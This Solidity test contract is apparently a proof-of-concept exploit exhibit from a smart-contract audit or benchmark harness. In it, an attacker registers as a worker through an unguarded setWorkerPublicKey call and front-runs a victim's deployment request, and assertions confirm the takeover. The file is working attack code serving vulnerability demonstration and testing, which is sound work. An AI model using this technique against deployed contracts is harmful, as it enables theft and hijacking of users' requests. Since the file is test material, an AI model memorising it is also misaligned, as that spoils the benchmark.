// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid1 = keccak256("pid1");
        bytes32 req1 = _createVictimRequest(victim, pid1);

        vm.startPrank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        bytes32 pid2 = keccak256("pid2");
        bytes32 req2 = _createVictimRequest(victim, pid2);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not in worker list");

        vm.startPrank(attacker);
        bool ok = _bypass(
            "attackerClaimsDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker not worker");

        vm.startPrank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "operation still works");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1 ether);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 10 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createVictimRequest(address victim, bytes32 pid) private returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }
}
